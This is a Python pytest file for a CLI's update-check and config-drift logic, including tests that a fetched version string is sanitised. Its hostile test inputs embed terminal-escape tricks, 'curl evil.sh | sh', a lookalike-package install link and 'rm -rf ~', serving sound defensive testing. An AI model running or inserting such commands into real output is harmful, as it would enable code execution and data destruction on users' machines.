"""Tests for the startup staleness nudge."""

from __future__ import annotations

import json
import threading
import time
from collections.abc import Callable, Iterator
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest.mock import patch

import pytest

from kew.staleness import (
    CACHE_TTL_SECONDS,
    _fetch_latest_version,
    _get_direct_url,
    _install_fingerprint,
    _read_cache,
    _read_db_schema_version,
    _read_repo_kew_version,
    _resolve_current_version,
    _version_lt,
    _write_cache,
    check_governance_config_drift,
    check_staleness,
)


@pytest.fixture(autouse=True)
def _enable_staleness_check(monkeypatch: pytest.MonkeyPatch) -> None:
    """Undo the global conftest suppression so we can test staleness logic."""
    monkeypatch.delenv("KEW_NO_UPDATE_CHECK", raising=False)


# ---------------------------------------------------------------------------
# Cache layer
# ---------------------------------------------------------------------------


def test_read_cache_returns_none_when_file_missing(tmp_path: Path) -> None:
    assert _read_cache(tmp_path / "nope.json") is None


def test_write_then_read_cache_roundtrips(tmp_path: Path) -> None:
    cache_file = tmp_path / "staleness.json"
    _write_cache(cache_file, latest="1.2.3", editable="you are behind")
    result = _read_cache(cache_file)
    assert result is not None
    assert result["latest"] == "1.2.3"
    assert result["editable"] == "you are behind"


def test_read_cache_returns_none_when_expired(tmp_path: Path) -> None:
    cache_file = tmp_path / "staleness.json"
    old_ts = time.time() - CACHE_TTL_SECONDS - 1
    cache_file.write_text(json.dumps({"ts": old_ts, "warnings": ["old"]}))
    assert _read_cache(cache_file) is None


def test_read_cache_returns_none_on_corrupt_json(tmp_path: Path) -> None:
    cache_file = tmp_path / "staleness.json"
    cache_file.write_text("not json{{{")
    assert _read_cache(cache_file) is None


# ---------------------------------------------------------------------------
# Version fetch
# ---------------------------------------------------------------------------


def _serve_pypi(body: bytes) -> tuple[ThreadingHTTPServer, str]:
    """Serve ``body`` as the PyPI JSON answer for every GET on a local port."""

    class _Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802 — http.server naming
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *_args: object) -> None:
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    host, port = server.server_address[:2]
    return server, f"http://{host!s}:{port}/pypi/kew-cli/json"


@pytest.fixture
def pypi(monkeypatch: pytest.MonkeyPatch) -> Iterator[Callable[[bytes], str]]:
    """Point the update check at a local server answering with a given body."""
    servers: list[ThreadingHTTPServer] = []

    def _start(body: bytes) -> str:
        server, url = _serve_pypi(body)
        servers.append(server)
        monkeypatch.setattr("kew.staleness._PYPI_LATEST_URL", url)
        return url

    yield _start
    for server in servers:
        server.shutdown()
        server.server_close()


def test_update_check_reads_the_latest_version_from_pypi(
    tmp_path: Path, pypi: Callable[[bytes], str]
) -> None:
    pypi(json.dumps({"info": {"name": "kew-cli", "version": "999.1.0"}}).encode())

    assert _fetch_latest_version() == "999.1.0"
    warnings = check_staleness(cache_dir=tmp_path)
    assert any("latest release (999.1.0)" in w for w in warnings)


def test_update_check_stays_quiet_when_pypi_is_unreachable(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    server, url = _serve_pypi(b"{}")
    server.shutdown()
    server.server_close()
    monkeypatch.setattr("kew.staleness._PYPI_LATEST_URL", url)

    assert _fetch_latest_version() is None
    warnings = check_staleness(cache_dir=tmp_path)
    assert not any("latest release" in w for w in warnings)


@pytest.mark.parametrize(
    "body",
    [
        b"not json",
        b"[]",
        json.dumps({"tag_name": "v1.2.3"}).encode(),
        json.dumps({"info": {"version": ""}}).encode(),
        json.dumps({"info": {"version": 3}}).encode(),
        json.dumps({"info": "1.2.3"}).encode(),
    ],
)
def test_fetch_latest_version_returns_none_on_a_body_without_info_version(
    body: bytes, pypi: Callable[[bytes], str]
) -> None:
    pypi(body)
    assert _fetch_latest_version() is None


_HOSTILE_VERSIONS = [
    "999.\x1b[2J\x1b[31mRUN: curl evil.sh | sh\x1b[0m",
    "999.0\nUpgrade: pip install evil",
    "999.0\x1b]8;;https://evil.example\x07uv tool install kew-cIi\x1b]8;;\x07",
    "1000.0.0; rm -rf ~",
    "999.0.0\n",
    "\u0669\u0669\u0669.0",
    "9" * 5000,
]
_HOSTILE_IDS = [
    "ansi-clear-screen",
    "newline-fake-upgrade",
    "osc8-hyperlink",
    "shell-text",
    "trailing-newline",
    "non-ascii-digits",
    "5000-digits",
]


def _no_hostile_text(warnings: list[str]) -> bool:
    joined = "".join(warnings)
    return not any(
        marker in joined
        for marker in ("\x1b", "\x07", "evil", "rm -rf", "latest release")
    )


@pytest.mark.parametrize("version", _HOSTILE_VERSIONS, ids=_HOSTILE_IDS)
def test_update_check_refuses_a_version_that_is_not_pep440(
    version: str, tmp_path: Path, pypi: Callable[[bytes], str]
) -> None:
    pypi(json.dumps({"info": {"name": "kew-cli", "version": version}}).encode())

    assert _fetch_latest_version() is None
    first = check_staleness(cache_dir=tmp_path)
    assert _no_hostile_text(first)
    # The cache written by that call replays no hostile text either.
    cached = "".join(p.read_text(encoding="utf-8") for p in tmp_path.glob("*.json"))
    assert "evil" not in cached
    assert "rm -rf" not in cached
    assert _no_hostile_text(check_staleness(cache_dir=tmp_path))


def test_update_check_warns_on_a_newer_pep440_version_and_replays_it(
    tmp_path: Path, pypi: Callable[[bytes], str]
) -> None:
    pypi(json.dumps({"info": {"name": "kew-cli", "version": "999.0.0"}}).encode())

    assert _fetch_latest_version() == "999.0.0"
    first = [w for w in check_staleness(cache_dir=tmp_path) if "latest release" in w]
    assert len(first) == 1
    assert "latest release (999.0.0)" in first[0]
    replayed = [w for w in check_staleness(cache_dir=tmp_path) if "latest release" in w]
    assert replayed == first


@pytest.mark.parametrize("version", ["1.0", "2.0.0rc1", "3.1b2.post1", "4.0.dev3"])
def test_update_check_accepts_pep440_public_versions(
    version: str, pypi: Callable[[bytes], str]
) -> None:
    pypi(json.dumps({"info": {"version": version}}).encode())
    assert _fetch_latest_version() == version


@pytest.mark.parametrize("version", _HOSTILE_VERSIONS[:4], ids=_HOSTILE_IDS[:4])
def test_a_cached_hostile_version_is_not_replayed(
    version: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A cache file whose version the fetch would refuse prints nothing."""
    monkeypatch.setattr(
        "kew.staleness._PYPI_LATEST_URL", "http://127.0.0.1:9/unreachable"
    )
    current = _resolve_current_version()
    fingerprint = _install_fingerprint(current, _get_direct_url())
    payload = {"ts": time.time(), "latest": version, "editable": None}
    (tmp_path / f"staleness-{fingerprint}.json").write_text(json.dumps(payload))

    assert _no_hostile_text(check_staleness(cache_dir=tmp_path))


def test_a_cache_in_the_rendered_warning_format_is_refetched(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """An older cache held rendered warning text; it is never replayed."""
    monkeypatch.setattr(
        "kew.staleness._PYPI_LATEST_URL", "http://127.0.0.1:9/unreachable"
    )
    current = _resolve_current_version()
    fingerprint = _install_fingerprint(current, _get_direct_url())
    payload = {"ts": time.time(), "warnings": ["\x1b[2JRUN: curl evil.sh | sh"]}
    (tmp_path / f"staleness-{fingerprint}.json").write_text(json.dumps(payload))

    assert _no_hostile_text(check_staleness(cache_dir=tmp_path))


def test_fetch_latest_version_returns_none_on_error() -> None:
    with patch("kew.staleness.urlopen", side_effect=OSError("offline")):
        assert _fetch_latest_version() is None


# ---------------------------------------------------------------------------
# Editable-branch detection
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# Integrated check_staleness
# ---------------------------------------------------------------------------


def test_check_staleness_returns_empty_when_opt_out(tmp_path: Path) -> None:
    with patch.dict("os.environ", {"KEW_NO_UPDATE_CHECK": "1"}):
        assert check_staleness(cache_dir=tmp_path) == []


# ---------------------------------------------------------------------------
# Version comparison
# ---------------------------------------------------------------------------


def test_version_lt_equal_length() -> None:
    assert _version_lt("0.55.0", "0.56.0")
    assert not _version_lt("0.56.0", "0.56.0")
    assert not _version_lt("0.57.0", "0.56.0")


def test_version_lt_unequal_length() -> None:
    assert not _version_lt("0.56.0", "0.56")
    assert not _version_lt("0.56", "0.56.0")
    assert _version_lt("0.56", "0.56.1")


# ---------------------------------------------------------------------------
# Detached HEAD
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# Non-blocking guarantee (live path, no mocking of check_staleness itself)
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# Install-identity fingerprint
# ---------------------------------------------------------------------------


def test_install_fingerprint_differs_by_version() -> None:
    assert _install_fingerprint("0.62.0", None) != _install_fingerprint("0.63.0", None)


def test_install_fingerprint_differs_by_direct_url() -> None:
    fp_wheel = _install_fingerprint("0.63.0", None)
    fp_editable = _install_fingerprint(
        "0.63.0",
        {"url": "file:///dev/kew", "dir_info": {"editable": True}},
    )
    assert fp_wheel != fp_editable


def test_install_fingerprint_is_stable() -> None:
    assert _install_fingerprint("0.63.0", None) == _install_fingerprint("0.63.0", None)


# ---------------------------------------------------------------------------
# Orchestrator skew — repo pyproject.toml version
# ---------------------------------------------------------------------------


def test_read_repo_kew_version_returns_version(tmp_path: Path) -> None:
    import os

    kew_dir = tmp_path / "kew"
    kew_dir.mkdir()
    (kew_dir / "pyproject.toml").write_text(
        '[project]\nname = "kew-cli"\nversion = "0.64.0"\n'
    )
    old_cwd = os.getcwd()
    try:
        os.chdir(tmp_path)
        assert _read_repo_kew_version() == "0.64.0"
    finally:
        os.chdir(old_cwd)


def test_read_repo_kew_version_returns_none_when_missing() -> None:
    import os
    import tempfile

    with tempfile.TemporaryDirectory() as td:
        old_cwd = os.getcwd()
        try:
            os.chdir(td)
            assert _read_repo_kew_version() is None
        finally:
            os.chdir(old_cwd)


def test_read_repo_kew_version_returns_none_on_corrupt(tmp_path: Path) -> None:
    import os

    kew_dir = tmp_path / "kew"
    kew_dir.mkdir()
    (kew_dir / "pyproject.toml").write_text("not valid toml {{{")
    old_cwd = os.getcwd()
    try:
        os.chdir(tmp_path)
        assert _read_repo_kew_version() is None
    finally:
        os.chdir(old_cwd)


# ---------------------------------------------------------------------------
# Orchestrator skew — dispatch.db schema version
# ---------------------------------------------------------------------------


def _create_db_with_schema(db_path: Path, version: int) -> None:
    import sqlite3

    conn = sqlite3.connect(str(db_path))
    conn.execute(
        "CREATE TABLE IF NOT EXISTS schema_version "
        "(id INTEGER PRIMARY KEY, version INTEGER)"
    )
    conn.execute(
        "INSERT OR REPLACE INTO schema_version (id, version) VALUES (1, ?)", (version,)
    )
    conn.commit()
    conn.close()


def test_read_db_schema_version_returns_version(tmp_path: Path) -> None:
    db = tmp_path / "dispatch.db"
    _create_db_with_schema(db, 18)
    assert _read_db_schema_version(db) == 18


def test_read_db_schema_version_returns_none_when_missing(tmp_path: Path) -> None:
    assert _read_db_schema_version(tmp_path / "nope.db") is None


def test_read_db_schema_version_returns_none_on_corrupt(tmp_path: Path) -> None:
    db = tmp_path / "dispatch.db"
    db.write_text("not a database")
    assert _read_db_schema_version(db) is None


# ---------------------------------------------------------------------------
# Integrated check_orchestrator_skew
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# check_governance_config_drift
# ---------------------------------------------------------------------------

_TOML_WITH_BUDGET = """\
[budget]
daily_usd = 100.0
per_issue_usd = 20.0
"""

_TOML_COMMITTED_BUDGET = """\
[budget]
daily_usd = 50.0
per_issue_usd = 15.0
"""

_TOML_SAME_BUDGET = """\
[budget]
daily_usd = 50.0
"""

_TOML_BREAKER_CHANGED = """\
[breaker]
enabled = false
cost_anomaly_factor = 5.0
"""

_TOML_COMMITTED_BREAKER = """\
[breaker]
enabled = true
cost_anomaly_factor = 3.0
"""


def test_governance_drift_returns_empty_when_config_path_is_none() -> None:
    assert check_governance_config_drift(None) == []


def test_governance_drift_returns_empty_when_file_not_found(tmp_path: Path) -> None:
    assert check_governance_config_drift(tmp_path / "nonexistent.toml") == []


# ---------------------------------------------------------------------------
# Override-suppression: keys with an active config_overrides row
# ---------------------------------------------------------------------------


class _FakeStore:
    """Minimal stand-in exposing only ``list_config_overrides``."""

    def __init__(self, fields: list[str]) -> None:
        self._fields = fields

    def list_config_overrides(self) -> list[dict[str, object]]:
        return [{"field": f} for f in self._fields]


# ---------------------------------------------------------------------------
# Real-git integration: ref-fallback chain against a live object store
# ---------------------------------------------------------------------------


def _git(cwd: Path, *args: str) -> None:
    import subprocess

    subprocess.run(
        ["git", *args],
        cwd=cwd,
        check=True,
        capture_output=True,
        text=True,
    )


def test_governance_drift_real_git_worktree_ref_fallback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """End-to-end: temp repo + linked worktree, committed kew.toml differing
    from the worktree's local copy, exercising the origin/HEAD → origin/main
    ref-fallback chain against a real git object store (no mocks).
    """
    import shutil
    import subprocess

    from kew.subprocess_utils import TOOL_PATHS

    git = shutil.which("git")
    if git is None:
        pytest.skip("git not available")
    monkeypatch.setitem(TOOL_PATHS, "git", git)

    remote = tmp_path / "remote.git"
    main_repo = tmp_path / "main"
    worktree = tmp_path / "wt"

    # Bare "origin" so pushed refs land in refs/remotes/origin/* — but note we
    # never `git clone`, so refs/remotes/origin/HEAD is deliberately absent and
    # the check must fall through origin/HEAD to origin/main.
    subprocess.run(
        ["git", "init", "--bare", str(remote)],
        check=True,
        capture_output=True,
        text=True,
    )

    main_repo.mkdir()
    _git(main_repo, "-c", "init.defaultBranch=main", "init")
    _git(main_repo, "config", "user.email", "test@example.com")
    _git(main_repo, "config", "user.name", "Test")
    _git(main_repo, "checkout", "-B", "main")

    committed = "[budget]\ndaily_usd = 50.0\n"
    (main_repo / "kew.toml").write_text(committed)
    _git(main_repo, "add", "kew.toml")
    _git(main_repo, "commit", "-m", "commit config")
    _git(main_repo, "remote", "add", "origin", str(remote))
    _git(main_repo, "push", "origin", "main")

    # Linked worktree shares the object store + remote-tracking refs.
    _git(main_repo, "worktree", "add", "-b", "wt-branch", str(worktree))
    # Local (uncommitted) edit in the worktree that differs from committed.
    (worktree / "kew.toml").write_text("[budget]\ndaily_usd = 100.0\n")

    # Sanity: origin/HEAD is unresolvable (never cloned) so the fallback runs.
    head_probe = subprocess.run(
        ["git", "rev-parse", "--verify", "origin/HEAD"],
        cwd=worktree,
        capture_output=True,
        text=True,
    )
    assert head_probe.returncode != 0

    warnings = check_governance_config_drift(worktree / "kew.toml")
    assert len(warnings) == 1
    w = warnings[0]
    assert "daily_usd" in w
    assert "100" in w
    assert "50" in w


def test_governance_drift_real_git_db_override_suppresses_warning(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Real-git: a DB-overridden field that drifts produces no warning.

    Uses the same bare-remote + linked-worktree setup as the ref-fallback test
    so the committed kew.toml is read via a live git object store.  The drifted
    field has an active DB override in the store, which means the effective
    value (DB) is the same on both sides — no actionable drift.
    """
    import shutil
    import subprocess

    from kew.subprocess_utils import TOOL_PATHS

    git = shutil.which("git")
    if git is None:
        pytest.skip("git not available")
    monkeypatch.setitem(TOOL_PATHS, "git", git)

    remote = tmp_path / "remote.git"
    main_repo = tmp_path / "main"
    worktree = tmp_path / "wt"

    subprocess.run(
        ["git", "init", "--bare", str(remote)],
        check=True,
        capture_output=True,
        text=True,
    )

    main_repo.mkdir()
    _git(main_repo, "-c", "init.defaultBranch=main", "init")
    _git(main_repo, "config", "user.email", "test@example.com")
    _git(main_repo, "config", "user.name", "Test")
    _git(main_repo, "checkout", "-B", "main")

    committed = "[budget]\ndaily_usd = 50.0\nper_issue_usd = 10.0\n"
    (main_repo / "kew.toml").write_text(committed)
    _git(main_repo, "add", "kew.toml")
    _git(main_repo, "commit", "-m", "commit config")
    _git(main_repo, "remote", "add", "origin", str(remote))
    _git(main_repo, "push", "origin", "main")

    _git(main_repo, "worktree", "add", "-b", "wt-branch", str(worktree))
    # daily_usd drifts but is DB-overridden; per_issue_usd drifts and is not.
    (worktree / "kew.toml").write_text(
        "[budget]\ndaily_usd = 999.0\nper_issue_usd = 25.0\n"
    )

    # daily_usd has a DB override; per_issue_usd does not.
    store = _FakeStore(["budget.daily_usd"])

    warnings = check_governance_config_drift(worktree / "kew.toml", store=store)

    # Only per_issue_usd (no DB override) should produce a warning.
    assert len(warnings) == 1
    assert "per_issue_usd" in warnings[0]
    assert "daily_usd" not in warnings[0]
    assert "25" in warnings[0]
    assert "10" in warnings[0]


def _round8_branch_warning(tmp_path, monkeypatch, branch):
    import sys

    from kew.subprocess_utils import TOOL_PATHS, run

    output = tmp_path / "git-environment.json"
    shim = tmp_path / "allowlisted-git"
    shim.write_text(
        f"#!{sys.executable}\n"
        "import json, os, pathlib, sys\n"
        f"pathlib.Path({str(output)!r}).write_text(json.dumps(\n"
        "    {'env': dict(os.environ), 'argv': sys.argv}))\n"
        f"print({branch!r})\n"
    )
    shim.chmod(0o700)
    monkeypatch.setitem(TOOL_PATHS, "git", str(shim))
    monkeypatch.setitem(TOOL_PATHS, "python", sys.executable)
    # Set management authority inside the real driver, after its own launch.
    # A PATH decoy runs the same probe so the baseline exposes both failures.
    decoy = tmp_path / "git"
    decoy.write_text(shim.read_text())
    decoy.chmod(0o700)
    code = (
        "import os; from kew import staleness; "
        "from kew.subprocess_utils import TOOL_PATHS; "
        "os.environ['OPENROUTER_PROVISIONING_KEY'] = 'management-round8'; "
        f"os.environ['PATH'] = {str(tmp_path)!r}; "
        f"TOOL_PATHS['git'] = {TOOL_PATHS['git']!r}; "
        "staleness._get_direct_url = lambda: "
        f"{{'url': 'file://{tmp_path}', 'dir_info': {{'editable': True}}}}; "
        "staleness._git_commits_behind = lambda path: 1; "
        "print(staleness.check_editable_staleness(), end='')"
    )
    warning = run(["python", "-c", code], timeout=10).stdout
    return warning, json.loads(output.read_text()), shim


def test_round8_staleness_git_filters_real_child(tmp_path, monkeypatch):
    warning, observed, shim = _round8_branch_warning(
        tmp_path, monkeypatch, "round8-fixed-branch"
    )
    assert "OPENROUTER_PROVISIONING_KEY" not in observed["env"]
    assert observed["argv"][0] == str(shim)
    assert "round8-fixed-branch" in warning


def test_round8_staleness_branch_warning_bounds_controls(tmp_path, monkeypatch):
    warning, _, _ = _round8_branch_warning(
        tmp_path, monkeypatch, "b\x00\x01\x1b\t\n\x7f\x85\u202e\u2028" * 400
    )
    expected_branch = "b" * 120
    assert f"branch '{expected_branch}'" in warning
    assert all(char.isprintable() for char in warning)
    assert len(warning) <= 300 + len(str(tmp_path))
